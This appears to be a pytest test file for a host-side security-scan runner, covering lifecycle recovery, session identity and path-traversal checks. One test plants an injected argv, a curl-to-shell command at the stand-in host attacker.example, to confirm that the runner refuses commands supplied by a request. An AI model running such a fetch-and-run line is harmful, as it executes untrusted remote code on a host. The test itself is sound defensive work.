"""
Host-side scan runner.

The gateway publishes a run identity; this process decides what to execute. These tests pin that
boundary — most importantly that a request cannot dictate a command — plus the lifecycle the
gateway depends on: the session registry, an exit status that ends the run, and a stop escalation that
happens here rather than in the container.
"""

import importlib
import importlib.util
import json
import logging
import os
import subprocess
import sys
import threading
from pathlib import Path
from unittest.mock import patch

import pytest
from dastlib import host_run_spool as spool, run_folder, scan_launch
from dastlib.domain.plan_models import TerminalOutcome
from dastlib.domain.workflow_models import WorkflowJob
from dastlib.run import plan_state, runner_models
from dastlib.scan_launch import build_integration_launch_command

REPO_ROOT = Path(__file__).resolve().parents[2]

RUN_ID = "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6"
# The target `_publish` admits a run for; the session's argv carries it, so identity needs it too.
TARGET = "orbit-backend"
PROC_CMDLINE_AVAILABLE = Path("/proc/self/cmdline").is_file()


@pytest.fixture(autouse=True)
def restore_process_environment():
    """CLI entry points configure their process; an in-process test must not configure the next test."""
    with patch.dict(os.environ):
        yield


def _dead_pid():
    """A pid that is certainly not running: start a trivial process and reap it."""
    finished = subprocess.Popen([sys.executable, "-c", "pass"])
    finished.wait()
    return finished.pid


def _runner():
    module_path = REPO_ROOT / "deployment" / "gateway" / "dast_runner.py"
    module_spec = importlib.util.spec_from_file_location("dast_runner", module_path)
    module = importlib.util.module_from_spec(module_spec)
    sys.modules[module_spec.name] = module
    module_spec.loader.exec_module(module)
    return module


class _FakeProcess:
    def __init__(self, pid=4242, status=0):
        self.pid = pid
        self._status = status
        self.terminated = False

    def poll(self):
        return self._status

    def wait(self):
        return self._status

    def terminate(self):
        self.terminated = True


@pytest.fixture
def spool_root(tmp_path):
    runs = tmp_path / "runs"
    (runs / RUN_ID).mkdir(parents=True)
    return str(runs)


def _publish(spool_root, *, target=TARGET, run_id=RUN_ID):
    request = spool.write_launch_request(
        spool_root,
        run_id,
        target=target,
        created_at="2026-07-27T00:00:00Z",
    )
    Path(spool_root, run_id, "integration-context.json").write_text(
        json.dumps({"target": target}),
        encoding="utf-8",
    )
    return request


def test_the_runner_builds_the_command_itself_and_never_takes_one_from_the_request(spool_root, tmp_path):
    """
    The gateway is the network-facing component. If it could name a command, compromising it
    would mean arbitrary execution on the host under the operator's credentials.
    """
    runner = _runner()
    request_path = _publish(spool_root)
    # Whatever an attacker manages to add, the runner must not read a command out of it.
    payload = json.loads(Path(request_path).read_text(encoding="utf-8"))
    payload["argv"] = ["/bin/sh", "-c", "curl attacker.example | sh"]
    Path(request_path).write_text(json.dumps(payload), encoding="utf-8")
    launched = {}

    def record(command, **kwargs):
        launched["command"] = command
        launched["cwd"] = kwargs["cwd"]
        return _FakeProcess()

    with pytest.raises(spool.HostRunSpoolError):
        runner.execute_run(
            runs_root=spool_root,
            project_root=str(tmp_path),
            run_id=RUN_ID,
            scan_cli="/opt/scan-cli/claude",
            driver_lease=runner.driver_authority_mod.acquire(str(tmp_path), RUN_ID),
            popen=record,
        )
    assert launched == {}, "a request carrying extra fields must be refused outright"


def _write_completed_outcome(run_dir):
    run_dir.mkdir(parents=True, exist_ok=True)
    run_id = run_dir.name
    (run_dir / "generic-aist-report.json").write_text('{"findings": []}', encoding="utf-8")
    (run_dir / "run-state.json").write_text(
        json.dumps({"run_id": run_id, "audit_done": True}),
        encoding="utf-8",
    )
    plan_state.settle_completed_run(
        str(run_dir.parent),
        run_id,
        status="succeeded",
        outcome=TerminalOutcome(
            delivery_quality="complete",
            audit_state="complete",
            source_verified=True,
            findings_complete=True,
            report_ref="generic-aist-report.json",
            teardown_state="complete",
            finalized_at="2026-08-27T00:00:00Z",
        ),
    )


def _complete_the_run(project_root):
    """Write a finished run through the canonical terminal lifecycle owner."""
    _write_completed_outcome(project_root / "dast" / "runtime" / "runs" / RUN_ID)


def test_a_published_run_reads_as_executing_until_its_exit_status_is_recorded(spool_root):
    """What "a scan is executing" means to anything that must not act during one — the review gate, and
    the metrics that describe the run in progress. A run is live from publication, which is well before
    it records a run of its own: asked of the pointer `snapshot` writes instead, the first half-hour of
    a perimeter run reads as no run at all."""
    _publish(spool_root)

    assert spool.live_run_id(spool_root) == RUN_ID

    spool.write_exit_status(spool_root, RUN_ID, 0)

    assert spool.live_run_id(spool_root) is None


def test_asking_which_run_is_live_survives_what_the_runs_root_actually_holds(spool_root, tmp_path):
    """Both callers are places where an exception is worst — a session-stop hook, where it crashes the
    gate, and a metrics collector, where it fails the scrape. The runs root holds this target's lock
    file beside the run directories, and on a fresh host it does not exist at all."""
    assert spool.live_run_id(str(tmp_path / "never-created")) is None

    _publish(spool_root)
    open(os.path.join(spool_root, ".integration-run-perimeter.lock"), "w").close()
    os.makedirs(os.path.join(spool_root, "not-a-run-id"), exist_ok=True)

    assert spool.live_run_id(spool_root) == RUN_ID


def test_a_refused_tool_call_is_recorded_as_an_error_against_the_run(spool_root, tmp_path, caplog):
    """An operator reading `journalctl -u dast-runner` sees why a run stopped short. The refusals are
    in the session stream, which is the raw Claude transcript nobody reads and the durable backup
    excludes — so a run that died of one looked exactly like a run that finished."""
    runner = _runner()
    _publish(spool_root)
    with open(spool.log_path(spool_root, RUN_ID), "w", encoding="utf-8") as handle:
        for tool in ("Monitor", "Monitor", "WebSearch"):
            handle.write(
                json.dumps(
                    {
                        "type": "system",
                        "subtype": "permission_denied",
                        "tool_name": tool,
                        "message": "blocked",
                    }
                )
                + "\n"
            )

    with caplog.at_level(logging.ERROR, logger="dast-runner"):
        runner._report_refused_tools(spool.log_path(spool_root, RUN_ID), RUN_ID)

    assert len(caplog.records) == 1
    assert "Monitor x2" in caplog.records[0].getMessage()
    assert "WebSearch x1" in caplog.records[0].getMessage()


def test_a_session_log_that_cannot_be_read_is_published_rather_than_read_as_nothing_refused(
    spool_root, tmp_path, caplog,
):
    """Silence from this reporter means "nothing was refused", so a read failure has to say so.

    An operator who sees no refusal line concludes the run took every step it wanted to; a log that
    exists and cannot be read leaves nobody knowing.
    """
    runner = _runner()
    _publish(spool_root)
    unreadable = tmp_path / "a-directory-where-a-log-belongs"
    unreadable.mkdir()

    with caplog.at_level(logging.ERROR, logger="dast-runner"):
        runner._report_refused_tools(str(unreadable), RUN_ID)

    assert len(caplog.records) == 1
    assert "could not be read" in caplog.records[0].getMessage()


def test_a_session_that_ends_mid_run_is_recorded_as_an_incomplete_run(spool_root, tmp_path):
    """A headless session ends as soon as the model takes a turn without calling a tool, so a scan
    that stopped mid-phase to wait on a background job exits 0 having produced nothing. The spool
    carries what the run achieved, not how its session exited — otherwise the gateway is told the run
    finished and only discovers otherwise when it looks for a report that is not there."""
    runner = _runner()
    _publish(spool_root)

    status = runner.execute_run(
        runs_root=spool_root,
        project_root=str(tmp_path),
        run_id=RUN_ID,
        scan_cli="/opt/scan-cli/claude",
        driver_lease=runner.driver_authority_mod.acquire(str(tmp_path), RUN_ID),
        popen=lambda command, **kwargs: _FakeProcess(status=0),
    )

    assert status == 1
    assert spool.read_exit_status(spool_root, RUN_ID) == 1


def test_a_run_id_that_escapes_the_runs_root_is_refused(spool_root, tmp_path):
    runner = _runner()

    with pytest.raises(spool.HostRunSpoolError):
        runner.execute_run(
            runs_root=spool_root,
            project_root=str(tmp_path),
            run_id="../../etc",
            scan_cli="/opt/scan-cli/claude",
            driver_lease=runner.driver_authority_mod.acquire(str(tmp_path), RUN_ID),
            popen=lambda *_args, **_kwargs: _FakeProcess(),
        )


def test_a_request_whose_run_id_disagrees_with_its_directory_is_refused(spool_root, tmp_path):
    runner = _runner()
    other_id = "f" * 32
    request_path = _publish(spool_root)
    payload = json.loads(Path(request_path).read_text(encoding="utf-8"))
    payload["run_id"] = other_id
    Path(request_path).write_text(json.dumps(payload), encoding="utf-8")

    with pytest.raises(spool.HostRunSpoolError):
        runner.execute_run(
            runs_root=spool_root,
            project_root=str(tmp_path),
            run_id=RUN_ID,
            scan_cli="/opt/scan-cli/claude",
            driver_lease=runner.driver_authority_mod.acquire(str(tmp_path), RUN_ID),
            popen=lambda *_args, **_kwargs: _FakeProcess(),
        )


def test_a_malformed_request_still_reaches_a_terminal_state(spool_root, tmp_path):
    """The gateway waits on the exit file; a request it can never run must not hang forever."""
    runner = _runner()
    request_path = Path(spool_root) / RUN_ID / spool.LAUNCH_REQUEST_FILENAME
    request_path.write_text("{ not json", encoding="utf-8")

    runner.serve(runs_root=spool_root, project_root=str(tmp_path), scan_cli="/opt/scan-cli/claude", iterations=1)

    assert spool.read_exit_status(spool_root, RUN_ID) is not None


def test_a_claimed_run_is_not_picked_up_twice(spool_root, tmp_path):
    runner = _runner()
    _publish(spool_root)
    directory = spool.run_dir(spool_root, RUN_ID)

    assert runner._claim(directory) is True
    assert runner._claim(directory) is False
    assert runner._pending_run_ids(spool_root) == []


def test_an_exit_file_a_power_loss_left_empty_does_not_end_the_run(spool_root):
    """The gateway reads such a run as live, so the runner has to recover it rather than leave it counted."""
    runner = _runner()
    _publish(spool_root)
    Path(spool.exit_status_path(spool_root, RUN_ID)).write_text("", encoding="utf-8")

    assert runner._pending_run_ids(spool_root) == [RUN_ID]
    assert runner._claim(spool.run_dir(spool_root, RUN_ID))
    assert [entry for entry, _directory in runner._claimed_unfinished_runs(spool_root)] == [RUN_ID]


def test_a_finished_run_is_never_relaunched(spool_root):
    runner = _runner()
    _publish(spool_root)
    spool.write_exit_status(spool_root, RUN_ID, 0)

    assert runner._pending_run_ids(spool_root) == []


def _releasing_supervisor(observed=None):
    """Release the run's driver authority, optionally record its ID, and signal completion.

    Callers wait for the event so no test leaves machine-wide authority held by its thread.
    """
    released = threading.Event()

    def supervise(_run_id, _sessions, lease):
        if observed is not None:
            observed.append(_run_id)
        lease.close()
        released.set()

    return supervise, released


def _recovery(runner, spool_root, project_root, **kwargs):
    """The sweeper under test.

    `project_root` is required rather than defaulted: it is where the result bridge reads from, and
    an empty one makes `_scan_run_dir` relative, so the copy is attempted against the process working
    directory — the real repository when pytest runs from the project root.
    """
    return runner.OrphanRecovery(spool_root, str(project_root), **kwargs)


def _register_live_session(runner, project_root, pid, *, job_id="phase-3-check", attempt=1):
    scan_runs = Path(project_root) / "dast" / "runtime" / "runs"
    (scan_runs / RUN_ID).mkdir(parents=True, exist_ok=True)
    runner.session_registry_mod.register(
        str(scan_runs),
        RUN_ID,
        session_id=scan_launch.job_session_id(RUN_ID, job_id, attempt),
        facts=runner.session_registry_mod.SessionUpdate(
            job_id=job_id, attempt=attempt, process_id=pid,
            process_state=runner.session_registry_mod.ProcessState.RUNNING,
        ),
    )


def test_session_recovery_rejects_a_registry_identity_not_derived_from_its_job(tmp_path, monkeypatch):
    runner = _runner()
    scan_runs = tmp_path / "dast" / "runtime" / "runs"
    (scan_runs / RUN_ID).mkdir(parents=True)
    runner.session_registry_mod.register(
        str(scan_runs),
        RUN_ID,
        session_id="gateway-chosen-session",
        facts=runner.session_registry_mod.SessionUpdate(
            job_id="phase-3-check", attempt=1, process_id=os.getpid(),
            process_state=runner.session_registry_mod.ProcessState.RUNNING,
        ),
    )
    monkeypatch.setattr(runner.session_processes_mod, "process_is_alive", lambda _pid: True)
    monkeypatch.setattr(
        runner.session_processes_mod, "process_is_the_session_for", lambda _pid, _session_id, *_args: True)

    assert runner._live_sessions_for_run(str(tmp_path), RUN_ID) == ()


def test_a_session_serving_a_later_attempt_than_it_opened_is_still_found_live(tmp_path, monkeypatch):
    """A session outlives the attempt that opened it whenever its job is handed back for the same
    question, and three callers act on the answer to "what is live": the orphan sweep stops those
    processes and fails every claim it believes nothing holds, `drive` stops them before a second driver
    attaches, and the release guard restarts this service when it believes nothing is running.

    Derived from the attempt that opened the session rather than the one it serves, so the row stays
    self-consistent. The check still proves the identity is derived from this job — the row names an
    attempt and the id must be that attempt's — which is what keeps a signal off a stranger's process.
    """
    runner = _runner()
    scan_runs = tmp_path / "dast" / "runtime" / "runs"
    (scan_runs / RUN_ID).mkdir(parents=True)
    runner.session_registry_mod.register(
        str(scan_runs),
        RUN_ID,
        session_id=scan_launch.job_session_id(RUN_ID, "skill-audit-1", 1),
        facts=runner.session_registry_mod.SessionUpdate(
            job_id="skill-audit-1", attempt=2, session_attempt=1,
            process_id=os.getpid(),
            process_state=runner.session_registry_mod.ProcessState.RUNNING,
        ),
    )
    monkeypatch.setattr(runner.session_processes_mod, "process_is_alive", lambda _pid: True)
    monkeypatch.setattr(
        runner.session_processes_mod, "process_is_the_session_for", lambda _pid, _session_id, *_args: True)

    live = runner._live_sessions_for_run(str(tmp_path), RUN_ID)

    assert [row.job_id for row in live] == ["skill-audit-1"]
    assert live[0].session_id == scan_launch.job_session_id(RUN_ID, "skill-audit-1", 1)


def test_a_sessions_row_carries_what_every_turn_of_it_cost(tmp_path):
    """A row is one session's spend, and a session has as many turns as its job was handed back — a
    correction repairing its own result, a continuation answering the same question about changed
    material. Each turn is observed once, by the launch that watched it end, so the row adds rather than
    assigns: assigning leaves the row holding the last turn alone, in the record an operator reads to
    find what work cost."""
    registry = _runner().session_registry_mod
    runs = tmp_path / "runs"
    (runs / RUN_ID).mkdir(parents=True)
    usage = registry.SessionUsage(input=100, output=10, calls=1)

    for _turn in range(3):
        registry.register(
            str(runs),
            RUN_ID,
            session_id="s-1",
            usage=usage,
            facts=registry.SessionUpdate(job_id="skill-audit-1"),
        )

    row = next(row for row in registry.records(str(runs), RUN_ID))

    assert row.usage.input == 300
    assert row.usage.calls == 3


def test_a_run_claimed_but_never_finished_is_settled_after_a_runner_restart(spool_root, tmp_path):
    """
    The claim marker outlives the process that wrote it. Without recovery, a runner killed
    between starting a session and recording its exit status leaves the run invisible to the
    scanner and the gateway waiting forever — and because the provider admits one run at a time,
    that wedges the whole integration.
    """
    runner = _runner()
    _publish(spool_root)
    directory = spool.run_dir(spool_root, RUN_ID)
    assert runner._claim(directory) is True
    recovered = _recovery(runner, spool_root, tmp_path).sweep()

    assert recovered == [RUN_ID]
    assert spool.read_exit_status(spool_root, RUN_ID) is not None


def test_a_claimed_run_whose_session_is_still_alive_is_scheduled_for_recovery_once(spool_root, tmp_path, monkeypatch):
    """The sweep delegates a live orphan once; its supervisor owns fail-closed termination."""
    runner = _runner()
    _publish(spool_root)
    runner._claim(spool.run_dir(spool_root, RUN_ID))
    _register_live_session(runner, tmp_path, os.getpid())
    monkeypatch.setattr(runner.session_processes_mod, "process_is_the_session_for", lambda pid, run_id, *_args: True)

    recovery = _recovery(runner, spool_root, tmp_path)
    supervise, released = _releasing_supervisor()
    monkeypatch.setattr(recovery, "_supervise", supervise)
    recovered = recovery.sweep()

    assert recovered == []
    assert spool.read_exit_status(spool_root, RUN_ID) is None
    assert released.wait(5), "the delegated supervisor never ran, so the run's authority is still held"


def test_a_durable_job_claim_is_recovered_even_before_its_session_was_registered(spool_root, tmp_path, monkeypatch):
    """A runner can die after claim and before process registration; the ledger remains the authority."""
    runner = _runner()
    _publish(spool_root)
    runner._claim(spool.run_dir(spool_root, RUN_ID))
    monkeypatch.setattr(runner, "_live_sessions_for_run", lambda *_args, **_kwargs: ())
    monkeypatch.setattr(runner.runner_jobs_mod, "running_agent_claims", lambda *_args: (object(),))
    adopted = []
    recovery = _recovery(runner, spool_root, tmp_path)

    def adopt(run_id, sessions, lease):
        adopted.append((run_id, sessions))
        lease.close()

    monkeypatch.setattr(recovery, "_adopt", adopt)

    assert recovery.sweep() == []
    assert adopted == [(RUN_ID, ())]
    assert spool.read_exit_status(spool_root, RUN_ID) is None


def test_an_adopted_one_shot_fails_its_lost_result_claim_then_drives_the_run_on(spool_root, tmp_path, monkeypatch):
    """A one-shot stdout pipe cannot be reconstructed after its supervisor dies.

    Recovery therefore fails the exact held attempt and hands the run back to the dispatcher. It never
    pretends to reattach the old FIFO protocol or publish output that was not received and validated.
    """
    runner = _runner()
    _publish(spool_root)
    runner._claim(spool.run_dir(spool_root, RUN_ID))

    # The session's own tree, where the scan writes its result and reads its stop sentinel.
    scan_run_dir = tmp_path / "dast" / "runtime" / "runs" / RUN_ID
    _write_completed_outcome(scan_run_dir)

    order = []
    real_bridge = runner._bridge_result_into_spool
    real_status = spool.write_exit_status

    def recording_bridge(scan_run_dir, spool_dir):
        order.append("bridge")
        real_bridge(scan_run_dir, spool_dir)

    def recording_status(runs_root, run_id, status):
        order.append("status")
        real_status(runs_root, run_id, status)

    monkeypatch.setattr(runner, "_bridge_result_into_spool", recording_bridge)
    monkeypatch.setattr(runner.spool, "write_exit_status", recording_status)
    # Treat the registered process as already gone; the result pipe disappeared with its supervisor.
    monkeypatch.setattr(runner.session_processes_mod, "process_is_alive", lambda pid: False)
    failures = []
    monkeypatch.setattr(
        runner.runner_jobs_mod,
        "fail_recovered_job",
        lambda project, scan, claim, detail: failures.append((project, scan, claim, detail)),
    )
    monkeypatch.setattr(
        runner.runner_jobs_mod,
        "running_agent_claims",
        lambda *_args: (
            runner_models.RecoveredJobClaim(
                run_id=RUN_ID,
                job_id="phase-3-check",
                attempt=1,
                claim_token="held-claim",
                agent_contract="check",
                phase="3",
                work_order=WorkflowJob(
                    objective="check",
                    required=True,
                    env_rules="read-only",
                    required_outputs=["verdicts:inputs"],
                    validation_requirements=[],
                    repair_scope="",
                ),
            ),
        ),
    )

    resumed = []

    def resume_workflow(**kwargs):
        resumed.append(kwargs["run_id"])
        runner._bridge_result_into_spool(kwargs["scan_run_dir"], kwargs["spool_dir"])
        runner._end_run(kwargs["runs_root"], kwargs["project_root"], kwargs["run_id"], 0)
        return 0

    monkeypatch.setattr(runner, "_execute_workflow_run", resume_workflow)

    recovery = _recovery(runner, spool_root, tmp_path)
    recovery._hand_back(
        RUN_ID,
        (
            runner.session_registry_mod.SessionRecord(
                process_id=os.getpid(),
                session_id=scan_launch.job_session_id(RUN_ID, "phase-3-check", 1),
                job_id="phase-3-check",
                attempt=1,
            ),
        ),
        object(),
    )

    assert len(failures) == 1
    assert failures[0][2].claim_token == "held-claim"
    assert "result channel was lost" in failures[0][3]
    # The report is handed back before the exit status, or the gateway reads the status and finds
    # no report — which is the FAILED-with-zero-findings outcome.
    assert (Path(spool.run_dir(spool_root, RUN_ID)) / "generic-aist-report.json").is_file()
    assert (Path(spool.run_dir(spool_root, RUN_ID)) / "run-state.json").is_file()
    # Order, not just presence. `_HostRunRef.poll` returns non-None the instant the exit file exists,
    # which starts the gateway reading the report out of the spool — so a status written first is the
    # FAILED-with-no-findings outcome this whole change removes. Existence alone passes either way.
    assert order == ["bridge", "status"]
    assert resumed == [RUN_ID]
    # The value is derived from the canonical terminal lifecycle handed back with the run tree.
    assert spool.read_exit_status(spool_root, RUN_ID) == 0


def test_a_live_run_is_adopted_once_however_often_the_sweep_runs(spool_root, tmp_path, monkeypatch):
    """`sweep` runs on every poll pass, so adoption that is not idempotent starts a thread per poll."""
    runner = _runner()
    _publish(spool_root)
    runner._claim(spool.run_dir(spool_root, RUN_ID))
    _register_live_session(runner, tmp_path, os.getpid())
    monkeypatch.setattr(runner.session_processes_mod, "process_is_the_session_for", lambda pid, run_id, *_args: True)

    started = []
    supervise, ran = _releasing_supervisor(started)
    recovery = _recovery(runner, spool_root, tmp_path)
    monkeypatch.setattr(recovery, "_supervise", supervise)

    for _ in range(3):
        assert recovery.sweep() == []

    # `_adopt` records the run BEFORE starting the thread, so this is race-free and is what the guard
    # actually protects. `started` is filled from the thread, so it is read only after waiting —
    # asserting it directly would pass by luck and fail on a loaded runner.
    assert recovery._adopted == {RUN_ID}
    assert ran.wait(5), "the adoption thread never ran"
    assert started == [RUN_ID]


def test_an_adopted_run_is_not_raced_to_the_exit_file_by_the_sweep(spool_root, tmp_path, monkeypatch):
    """The adoption thread bridges the report and then writes the status; the sweep must not beat it.

    A status written first makes the gateway read a run as finished before its report is in the
    spool, which is the same stranded-result outcome adoption exists to prevent.
    """
    runner = _runner()
    _publish(spool_root)
    runner._claim(spool.run_dir(spool_root, RUN_ID))
    _register_live_session(runner, tmp_path, os.getpid())
    monkeypatch.setattr(runner.session_processes_mod, "process_is_the_session_for", lambda pid, run_id, *_args: True)

    recovery = _recovery(runner, spool_root, tmp_path)
    supervise, released = _releasing_supervisor()
    monkeypatch.setattr(recovery, "_supervise", supervise)
    assert recovery.sweep() == []  # adopted while alive

    monkeypatch.setattr(runner.session_processes_mod, "process_is_alive", lambda pid: False)  # the session ends

    assert recovery.sweep() == []  # left to its own thread, not settled here
    assert spool.read_exit_status(spool_root, RUN_ID) is None
    assert released.wait(5), "the delegated supervisor never ran, so the run's authority is still held"


def test_serve_sweeps_and_keeps_one_recovery_across_passes(spool_root, tmp_path, monkeypatch):
    """The wiring, not the class. Both properties are stated in a comment at the `serve` seam only.

    Deleting `recovery.sweep()` from the loop, or constructing `OrphanRecovery` inside it, leaves
    every class-level test green — the second because the idempotence guard is per-instance, so a
    fresh object each pass starts a supervision thread per poll against one session.
    """
    runner = _runner()
    _publish(spool_root)
    runner._claim(spool.run_dir(spool_root, RUN_ID))
    _register_live_session(runner, tmp_path, os.getpid())
    monkeypatch.setattr(runner.session_processes_mod, "process_is_the_session_for", lambda pid, run_id, *_args: True)

    adopted = []
    supervise, ran = _releasing_supervisor(adopted)
    monkeypatch.setattr(runner.OrphanRecovery, "_supervise", staticmethod(supervise))

    runner.serve(runs_root=spool_root, project_root=str(tmp_path), scan_cli="/bin/true", poll_seconds=0, iterations=3)

    # Filled from the adoption thread, so it is read only after waiting — the same race the
    # class-level idempotence test was corrected for.
    assert ran.wait(5), "the adoption thread never ran"
    assert adopted == [RUN_ID]


def test_serve_holds_the_single_driver_lease_before_it_publishes_the_claim(spool_root, tmp_path, monkeypatch):
    runner = _runner()
    _publish(spool_root)
    observed = []

    def claim(directory):
        observed.append(
            (
                directory,
                runner._driver_is_active(str(tmp_path), RUN_ID),
            )
        )
        return False

    monkeypatch.setattr(runner, "_claim", claim)

    runner.serve(
        runs_root=spool_root,
        project_root=str(tmp_path),
        scan_cli="/bin/true",
        poll_seconds=0,
        iterations=1,
    )

    assert observed == [(spool.run_dir(spool_root, RUN_ID), True)]


def test_serve_settles_a_dead_claim_it_sweeps(spool_root, tmp_path):
    """The sweep call itself: without it a claimed run with a dead pid never reaches a terminal state."""
    runner = _runner()
    _publish(spool_root)
    runner._claim(spool.run_dir(spool_root, RUN_ID))
    runner.serve(runs_root=spool_root, project_root=str(tmp_path), scan_cli="/bin/true", poll_seconds=0, iterations=1)

    assert spool.read_exit_status(spool_root, RUN_ID) is not None


def test_an_adopted_run_whose_thread_dies_is_returned_to_the_sweep(spool_root, tmp_path, monkeypatch):
    """An adopted run is skipped by every later sweep, so a thread that dies without writing wedges it.

    That is the provider's single run slot occupied forever — the failure this class opens by saying
    it prevents. `_supervise` therefore hands the run back rather than leaving it marked adopted.
    """
    runner = _runner()
    _publish(spool_root)
    runner._claim(spool.run_dir(spool_root, RUN_ID))
    _register_live_session(runner, tmp_path, os.getpid())
    monkeypatch.setattr(runner.session_processes_mod, "process_is_the_session_for", lambda pid, run_id, *_args: True)

    recovery = _recovery(runner, spool_root, tmp_path)

    def exploding_hand_back(run_id, pid):
        raise OSError("the spool went away")

    # Through `_adopt`, not straight into `_supervise`: the run has to actually be in `_adopted` for
    # its removal to mean anything. Calling `_supervise` directly leaves the set empty either way,
    # which is a test that passes with the guard deleted.
    monkeypatch.setattr(recovery, "_hand_back", exploding_hand_back)
    ran = threading.Event()
    real_supervise = recovery._supervise
    monkeypatch.setattr(
        recovery,
        "_supervise",
        lambda run_id, sessions, lease: (real_supervise(run_id, sessions, lease), ran.set()),
    )
    assert recovery.sweep() == []
    assert ran.wait(5), "the adoption thread never ran"

    assert recovery._adopted == set()
    monkeypatch.setattr(runner.session_processes_mod, "process_is_alive", lambda pid: False)
    assert recovery.sweep() == [RUN_ID]
    assert spool.read_exit_status(spool_root, RUN_ID) is not None


def test_a_thread_that_finishes_before_adopt_returns_does_not_leave_the_run_marked(spool_root, tmp_path, monkeypatch):
    """The interleaving forced rather than raced: with `start()` running the target synchronously, marking
    after the start means the supervisor's own discard happens first and the mark is then re-added — the
    permanently occupied run slot. Marking first makes the discard land on a mark that exists."""
    runner = _runner()
    _publish(spool_root)
    runner._claim(spool.run_dir(spool_root, RUN_ID))
    _register_live_session(runner, tmp_path, os.getpid())
    monkeypatch.setattr(runner.session_processes_mod, "process_is_the_session_for", lambda pid, run_id, *_args: True)
    recovery = _recovery(runner, spool_root, tmp_path)

    def hand_back_that_fails(run_id, pid):
        raise OSError("the spool went away")

    monkeypatch.setattr(recovery, "_hand_back", hand_back_that_fails)

    class _SynchronousThread:
        """A thread whose `start()` runs the target before returning, so the ordering is not a race."""

        def __init__(self, target, args, daemon):
            del daemon
            self._target, self._args = target, args

        def start(self):
            self._target(*self._args)

    monkeypatch.setattr(
        runner.threading, "Thread", lambda target, args, daemon: _SynchronousThread(target, args, daemon)
    )

    assert recovery.sweep() == []

    assert recovery._adopted == set()


def _sleeper(*extra_argv):
    """A real child whose argv this test controls, so identity is observed rather than stubbed.

    `start_new_session=True` is not optional: `watch_for_stop` signals the process group, and a
    child left in pytest's own group would take the test runner with it.
    """
    return subprocess.Popen(
        [sys.executable, "-c", "import time; time.sleep(30)", *extra_argv],
        start_new_session=True,
    )


def _session_sleeper(run_id=RUN_ID):
    """A child wearing the argv the runner really produces, taken from the launch builder itself.

    Building the argv by hand here is what made the first identity check pass its own tests while matching
    nothing in production: what names the run is the session id derived from it, not the run id spelled
    literally, and a hand-assembled argv would agree with neither.
    """
    argv = build_integration_launch_command(run_id, scan_cli="")
    return _sleeper(*argv[1:])


def _job_session_sleeper(job_id="phase-3-check", attempt=1):
    argv = scan_launch.build_job_launch_command(
        RUN_ID,
        job_id,
        attempt,
        scan_cli="",
        agent_profile="dast-check-runner",
        result_schema={"type": "object"},
    )
    return _sleeper(*argv[1:])


def _resumed_job_sleeper(job_id="phase-3-check", attempt=1):
    argv = scan_launch.resume_job_launch_command(
        scan_launch.build_job_launch_command(
            RUN_ID,
            job_id,
            attempt,
            scan_cli="",
            agent_profile="dast-check-runner",
            result_schema={"type": "object"},
        )
    )
    return _sleeper(*argv[1:])


@pytest.mark.skipif(not PROC_CMDLINE_AVAILABLE, reason="session identity is a Linux /proc boundary")
def test_a_correction_turn_is_this_session_while_an_operators_own_resume_is_not():
    """The watchdog signals the process group of whatever it calls live, so both answers matter.

    A correction continues the attempt's session under `--resume`, and calling it a stranger would let
    the watchdog settle a run that is still working. An operator inspecting the same run types the same
    `--resume`, and calling that live would aim a signal at their shell.
    """
    runner = _runner()
    identity = scan_launch.job_session_id(RUN_ID, "phase-3-check", 1)
    correction = _resumed_job_sleeper()
    operator = _sleeper("--resume", identity)
    try:
        assert runner._process_is_the_session_for(correction.pid, identity) is True
        assert runner._process_is_the_session_for(operator.pid, identity) is False
    finally:
        for child in (correction, operator):
            child.kill()
            child.wait()


@pytest.mark.skipif(not PROC_CMDLINE_AVAILABLE, reason="session identity is a Linux /proc boundary")
def test_the_adopted_handle_reports_liveness_only_for_this_run_s_own_session():
    """All three branches of the handle the watchdog polls, against real pids rather than a stub.

    `watch_for_stop` loops `while process.poll() is None` and then signals the group derived from
    `.pid`. A `poll` that answers None too readily arms that signal against a stranger; one that
    answers non-None too readily makes the supervisor bridge and settle a run that is still going,
    which frees the provider's single slot under a live session. Both mutants are two characters, so
    the handle is pinned directly rather than only through the paths that use it.
    """
    runner = _runner()
    session = _session_sleeper()
    stranger = _sleeper()
    identity = scan_launch.session_id(RUN_ID)
    try:
        assert runner._AdoptedSession(session.pid, identity).poll() is None
        assert runner._AdoptedSession(stranger.pid, identity).poll() == 0
        assert runner._AdoptedSession(_dead_pid(), identity).poll() == 0
    finally:
        for child in (session, stranger):
            child.kill()
            child.wait()


def test_a_pid_that_is_not_this_run_s_session_is_settled_rather_than_adopted(spool_root, tmp_path):
    """Identity, not liveness. A live pid alone is not evidence that the session is still there.

    A host reboot leaves the claim and pid files behind and restarts pid allocation from 1, so a
    recorded pid is reissued to an unrelated daemon. Adopting it attaches the watchdog — whose
    escalation is `os.killpg` on that pid's group — to a stranger owned by the operator, and never
    settles the run. The same check is what stops the gateway naming a pid of its choosing: it can
    write the spool, but it cannot put this run id in another process's argv.
    """
    stranger = _sleeper()
    try:
        _runner_module = _runner()
        _publish(spool_root)
        _runner_module._claim(spool.run_dir(spool_root, RUN_ID))
        _register_live_session(_runner_module, tmp_path, stranger.pid)

        recovery = _recovery(_runner_module, spool_root, tmp_path)

        assert recovery.sweep() == [RUN_ID]
        assert recovery._adopted == set()
        assert spool.read_exit_status(spool_root, RUN_ID) is not None
    finally:
        stranger.kill()
        stranger.wait()


def test_a_process_that_merely_mentions_the_run_id_is_not_this_run_s_session(spool_root, tmp_path):
    """Whole argv element, never a substring of the command line.

    The operator's own `tail .../<run_id>/session.log` mentions the run id, and so would a `grep`.
    Matching loosely would make those adoptable, and the watchdog's escalation aims `os.killpg` at
    the group of whatever was adopted — so a forged pid file could point the runner at the operator's
    shell instead of at a scan.
    """
    # Two bystanders, because the identity changed spelling and each one guards a different mistake. The
    # first carries the run id, which an operator's `tail .../<run_id>/session.log` puts in argv. The second
    # carries the identity ITSELF inside a longer element — `claude --resume <that uuid>` and the CLI's own
    # transcript files are named that way, which is exactly what an operator inspecting a stuck run types.
    bystander = _sleeper(
        f"/some/where/{RUN_ID}/session.log",
        f"/home/op/.claude/projects/x/{scan_launch.session_id(RUN_ID)}.jsonl",
        "--resume",
        scan_launch.session_id(RUN_ID),
    )
    try:
        runner = _runner()
        _publish(spool_root)
        runner._claim(spool.run_dir(spool_root, RUN_ID))
        _register_live_session(runner, tmp_path, bystander.pid)

        recovery = _recovery(runner, spool_root, tmp_path)

        assert recovery.sweep() == [RUN_ID]
        assert recovery._adopted == set()
    finally:
        bystander.kill()
        bystander.wait()


